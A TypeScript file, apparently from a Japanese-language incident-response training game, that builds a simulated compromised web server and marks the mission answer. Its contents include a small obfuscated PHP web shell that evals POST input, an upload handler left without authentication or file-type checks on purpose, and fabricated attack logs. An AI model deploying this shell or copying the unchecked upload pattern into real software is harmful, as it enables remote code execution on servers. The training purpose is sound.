import { dir, file, VirtualFileSystem } from "./vfs";

/**
 * M14 WEB INCIDENT 用のホスト argus-webhost (10.0.2.47)。Maya (ARGUS) の顧客の
 * 小さな公開サイトを載せた nginx + PHP-FPM サーバー。ホスティング業者から
 * 「アップロード先に見覚えのない PHP ファイルがある」と連絡が来た状態。
 *
 * 教材上の点 (`docs/03` Ch6 M14 / K01・M01 と同じ「悪性と無関係の弁別」型):
 * - ミッションの目的 (submit): /var/www/html/uploads/ に3つファイルがある。
 *   - `thumb.php`      = 攻撃者が設置した Web シェル。難読化 PHP、`eval($_POST[...])`。
 *                        外部 IP 203.0.113.42 が avatar-upload.php 経由で設置し、以後
 *                        およそ 30 時間、単一 IP・スクリプト UA で POST を反復している。
 *                        → 提出解答は `thumb.php`。
 *   - `profile_9f3c.png` = 正規の利用者 (81.2.69.144、ブラウザ UA、302 リダイレクト付き)
 *                        が1度アップロードし、数回 GET されただけの画像。→ デコイ。
 *   - `account/avatar-upload.php` = 悪用された投稿口。認証チェックも拡張子チェックも
 *                        ない (session_start だけで die しない)。これは「入口」であって
 *                        「設置物」ではない。→ デコイ。締め直しは Maya が行う。
 * - 弁別の手がかりは access.log のアクセスパターン: 誰が (認証済み利用者 vs 単一外部 IP)、
 *   何回 (1度 vs 反復)、どの時間帯に (日中 vs 深夜)、どの UA で (ブラウザ vs python-requests / curl)。
 *
 * Successor 必須 Trace / Hidden の観測点は置かない (`docs/15` §5 Ch6: 時間跳躍に一切
 * 触れない。Hidden の4マーカーは world.ts + K04 で配置済み)。malware 文字列マーカー
 * (`keep-reversible` 等) や relay 構造も書かない。
 *
 * ゲーム内テキストにスロット符牒 (M14 等) は出さない (`docs/15` 標準ルール)。
 */

const README = `argus-webhost — 顧客公開サイト (nginx + PHP-FPM)

- ドキュメントルート: /var/www/html/
- アクセスログ    : /var/log/nginx/access.log
- アップロード先  : /var/www/html/uploads/   (利用者のアバター画像)
- 調査用アカウントです。読み取りのみ。設定・ファイルの変更はしないこと。
`;

// Common Log Format。世界内の "現在" は 07/30 で、07/27〜07/28 のアクセスが対象。
// 3つのトークン (thumb.php / avatar-upload.php / profile_9f3c.png) はすべて literal で
// この本文に現れる (independent モードの submit ビルダーが discoveredAnswers から拾えるように)。
const ACCESS_LOG = `198.51.100.34 - - [27/Jul/2026:08:41:12 +0100] "GET / HTTP/1.1" 200 4127 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
198.51.100.34 - - [27/Jul/2026:08:41:14 +0100] "GET /static/style.css HTTP/1.1" 200 1840 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
198.51.100.34 - - [27/Jul/2026:08:41:15 +0100] "GET /about.php HTTP/1.1" 200 2210 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
66.249.66.1 - - [27/Jul/2026:10:02:55 +0100] "GET /robots.txt HTTP/1.1" 200 41 "-" "Googlebot/2.1 (+http://www.google.com/bot.html)"
203.0.113.42 - - [27/Jul/2026:03:14:07 +0100] "POST /account/avatar-upload.php HTTP/1.1" 200 41 "-" "python-requests/2.31.0"
203.0.113.42 - - [27/Jul/2026:03:14:39 +0100] "GET /uploads/thumb.php HTTP/1.1" 200 0 "-" "python-requests/2.31.0"
203.0.113.42 - - [27/Jul/2026:03:15:02 +0100] "POST /uploads/thumb.php HTTP/1.1" 200 512 "-" "python-requests/2.31.0"
203.0.113.42 - - [27/Jul/2026:03:22:41 +0100] "POST /uploads/thumb.php HTTP/1.1" 200 1840 "-" "python-requests/2.31.0"
81.2.69.144 - - [27/Jul/2026:11:19:58 +0100] "GET /account/ HTTP/1.1" 200 1990 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)"
81.2.69.144 - - [27/Jul/2026:11:20:31 +0100] "POST /account/avatar-upload.php HTTP/1.1" 302 0 "https://northgate-market.example/account/" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)"
81.2.69.144 - - [27/Jul/2026:11:20:32 +0100] "GET /uploads/profile_9f3c.png HTTP/1.1" 200 48213 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)"
81.2.69.144 - - [27/Jul/2026:11:20:33 +0100] "GET /account/ HTTP/1.1" 200 2040 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)"
92.40.170.3 - - [27/Jul/2026:13:05:18 +0100] "GET /uploads/profile_9f3c.png HTTP/1.1" 200 48213 "https://northgate-market.example/account/" "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5)"
203.0.113.42 - - [27/Jul/2026:06:45:20 +0100] "POST /uploads/thumb.php HTTP/1.1" 200 233 "-" "curl/8.4.0"
203.0.113.42 - - [27/Jul/2026:14:31:58 +0100] "POST /uploads/thumb.php HTTP/1.1" 200 4096 "-" "curl/8.4.0"
198.51.100.34 - - [27/Jul/2026:16:22:03 +0100] "GET /contact.php HTTP/1.1" 200 1774 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
203.0.113.42 - - [27/Jul/2026:21:58:40 +0100] "POST /uploads/thumb.php HTTP/1.1" 200 77 "-" "curl/8.4.0"
203.0.113.42 - - [28/Jul/2026:02:07:44 +0100] "POST /uploads/thumb.php HTTP/1.1" 200 15002 "-" "curl/8.4.0"
203.0.113.42 - - [28/Jul/2026:05:39:11 +0100] "POST /uploads/thumb.php HTTP/1.1" 200 3120 "-" "curl/8.4.0"
90.155.44.2 - - [28/Jul/2026:09:12:47 +0100] "GET / HTTP/1.1" 200 4127 "-" "Mozilla/5.0 (X11; Linux x86_64)"
203.0.113.42 - - [28/Jul/2026:09:52:13 +0100] "POST /uploads/thumb.php HTTP/1.1" 200 640 "-" "curl/8.4.0"
`;

const ERROR_LOG = `2026/07/27 03:14:07 [error] 41#41: *1201 FastCGI sent in stderr: "PHP message: PHP Warning:  move_uploaded_file(): file created outside of allowed upload dir" while reading response header from upstream, client: 203.0.113.42, server: northgate-market.example, request: "POST /account/avatar-upload.php HTTP/1.1"
2026/07/27 11:20:31 [error] 41#41: *1345 FastCGI sent in stderr: "PHP Notice:  Undefined index: caption" while reading response header from upstream, client: 81.2.69.144, server: northgate-market.example, request: "POST /account/avatar-upload.php HTTP/1.1"
`;

// アップロード先。thumb.php = Web シェル (難読化 PHP、eval($_POST[...])。1度 cat すれば
// 画像でないこと・攻撃者入力を実行することが一目で分かる)。profile_9f3c.png = 正規の画像。
const THUMB_PHP = `<?php
@error_reporting(0);
@set_time_limit(0);
$z = "aWYoaXNzZXQoJF9QT1NUWyJ4Il0pKXtAZXZhbCgkX1BPU1RbIngiXSk7fQ==";
@eval(base64_decode($z));
if (isset($_POST["x"])) { @eval($_POST["x"]); }
`;

const PROFILE_PNG = `‰PNG\r\n\n
[binary data — PNG image, 512x512, 8-bit/color RGBA, non-interlaced, 48213 bytes]
`;

// 正規だが脆弱なアップロードハンドラ。認証チェックも拡張子チェックもない
// (session_start はするが未ログインでも弾かない)。これが「入口」= 悪用された投稿口。
const AVATAR_UPLOAD_PHP = `<?php
// avatar upload handler
session_start();
$dir = __DIR__ . "/../uploads/";
$name = basename($_FILES["avatar"]["name"]);
// NOTE: 拡張子/MIME の検証なし、ログイン状態の確認なし
move_uploaded_file($_FILES["avatar"]["tmp_name"], $dir . $name);
header("Location: /account/");
`;

const INDEX_PHP = `<?php include "header.php"; ?>
<h1>Harbourside Goods</h1>
<p>地元の食材と雑貨のオンラインショップです。</p>
<?php include "footer.php"; ?>
`;

export function createArgusWebhostFileSystem(): VirtualFileSystem {
  const root = dir("/", [
    dir("var", [
      dir("www", [
        dir("html", [
          file("index.php", INDEX_PHP),
          file("about.php", "<?php include \"header.php\"; ?>\n<h1>About</h1>\n"),
          file("contact.php", "<?php include \"header.php\"; ?>\n<h1>Contact</h1>\n"),
          dir("static", [file("style.css", "body{font-family:system-ui;margin:0}\n")]),
          dir("account", [
            file("index.php", "<?php session_start(); /* account dashboard */ ?>\n"),
            file("avatar-upload.php", AVATAR_UPLOAD_PHP),
          ]),
          dir("uploads", [
            file("profile_9f3c.png", PROFILE_PNG),
            file("thumb.php", THUMB_PHP),
          ]),
        ]),
      ]),
      dir("log", [
        dir("nginx", [
          file("access.log", ACCESS_LOG),
          file("error.log", ERROR_LOG),
        ]),
      ]),
    ]),
    dir("home", [dir("webadmin", [file("README.txt", README)])]),
    dir("etc", [
      file("passwd", "root:x:0:0:root:/root:/bin/bash\nwebadmin:x:1000:1000:webadmin:/home/webadmin:/bin/bash\n"),
    ]),
    dir("root", []),
  ]);

  return new VirtualFileSystem(root);
}
